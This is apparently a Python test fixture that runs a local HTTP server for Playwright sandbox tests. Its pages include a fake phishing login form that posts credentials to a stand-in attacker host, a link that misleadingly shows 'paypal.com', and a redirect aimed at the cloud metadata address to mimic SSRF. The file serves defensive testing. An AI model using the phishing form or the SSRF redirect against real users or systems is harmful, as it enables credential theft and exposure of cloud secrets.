"""Local fixture HTTP server for Playwright sandbox tests."""

import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Generator

BENIGN_HTML = """<!DOCTYPE html>
<html>
<head><title>Company Portal</title></head>
<body>
    <h1>Welcome to the Employee Intranet</h1>
    <p>Please check your schedule.</p>
    <a href="/schedule">View Schedule</a>
</body>
</html>"""

FAKE_LOGIN_HTML = """<!DOCTYPE html>
<html>
<head><title>Account Verification</title></head>
<body>
    <h2>Security Alert: Please verify your credentials</h2>
    <form action="http://attacker-harvest.xyz/steal" method="POST">
        <label>Email: <input type="text" name="user"></label>
        <label>Password: <input type="password" name="pwd"></label>
        <button type="submit">Sign In</button>
    </form>
    <p>For help, visit <a href="http://malicious-dropzone.ru/phish">paypal.com</a></p>
</body>
</html>"""


class FixtureHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        # Silence console log spam during testing
        pass

    def do_GET(self):
        if self.path == "/benign":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(BENIGN_HTML.encode("utf-8"))

        elif self.path == "/fake-login":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(FAKE_LOGIN_HTML.encode("utf-8"))

        elif self.path == "/slow":
            # Sleep longer than the 5.0s navigation timeout
            time.sleep(6.5)
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"<html><body>Finally loaded</body></html>")

        elif self.path == "/redirect-internal":
            # 302 redirect attempting SSRF to cloud metadata
            self.send_response(302)
            self.send_header("Location", "http://169.254.169.254/latest/meta-data")
            self.end_headers()

        else:
            self.send_response(404)
            self.end_headers()


def run_fixture_server() -> Generator[str, None, None]:
    """Start local fixture HTTP server on loopback on a random free port."""
    server = HTTPServer(("127.0.0.1", 0), FixtureHandler)
    host, port = server.server_address
    base_url = f"http://{host}:{port}"

    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        yield base_url
    finally:
        server.shutdown()
        server.server_close()
